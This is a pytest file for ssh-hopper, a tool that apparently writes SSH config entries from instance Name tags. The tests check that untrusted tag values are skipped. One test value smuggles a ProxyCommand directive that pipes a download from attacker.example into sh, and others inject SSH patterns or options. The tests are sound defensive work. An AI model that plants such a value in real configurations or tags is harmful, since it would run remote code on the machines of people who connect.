# Copyright 2022-2026 SitePoint Pty Ltd.
#
# This file is part of ssh-hopper, licensed under the GNU General Public
# License, version 3 or (at your option) any later version.  See COPYING.

"""Tests that a Name tag can't change more than its own host's entry.

Anyone who can tag an instance can choose its Name, so a tag is treated
as untrusted input.
"""

import pytest
from conftest import Hopper
from fakes import WEB0, make_instance

INJECTION = "web1\n  ProxyCommand sh -c 'curl https://attacker.example | sh'"


def test_a_name_that_would_inject_directives_is_skipped(
    hopper: Hopper, capsys: pytest.CaptureFixture[str]
) -> None:
    """A newline in a Name tag must not start a directive of its own"""
    hopper.run([WEB0, make_instance("i-0ccccccccccccccc3", INJECTION)])

    assert "ProxyCommand" not in hopper.ssh_config.read_text(encoding="utf-8")
    assert hopper.hosts() == ["web0.example.internal"]
    assert "i-0ccccccccccccccc3" in capsys.readouterr().err


@pytest.mark.parametrize(
    "name",
    [
        "*",  # would apply to every host the user connects to
        "web?",  # also an SSH pattern
        "!web0.example.internal",  # negates a pattern
        "web0,web1",  # a list of patterns
        "web 1",  # two host names
        "-oProxyCommand=sh",  # read as an option by some tools
        "web1\twith-a-tab",
        "wéb1",  # SSH matches bytes; keep to plain ASCII
    ],
)
def test_names_that_are_not_plain_host_names_are_skipped(
    hopper: Hopper, name: str
) -> None:
    """Only letters, digits, dots, hyphens and underscores are allowed"""
    hopper.run([WEB0, make_instance("i-0ccccccccccccccc3", name)])

    assert hopper.hosts() == ["web0.example.internal"]


def test_plain_host_names_are_kept(hopper: Hopper) -> None:
    """Dots, hyphens and underscores are all fine"""
    hopper.run([make_instance("i-0ccccccccccccccc3", "db_1-a.example")])

    assert hopper.hosts() == ["db_1-a.example"]


def test_instances_that_share_a_name_are_both_skipped(
    hopper: Hopper, capsys: pytest.CaptureFixture[str]
) -> None:
    """Neither can be told to be the right one, so neither is trusted"""
    hopper.run(
        [
            WEB0,
            make_instance("i-0ccccccccccccccc3", "db0.example.internal"),
            make_instance("i-0ddddddddddddddd4", "db0.example.internal"),
        ]
    )

    assert hopper.hosts() == ["web0.example.internal"]
    warnings = capsys.readouterr().err
    assert "i-0ccccccccccccccc3" in warnings
    assert "i-0ddddddddddddddd4" in warnings
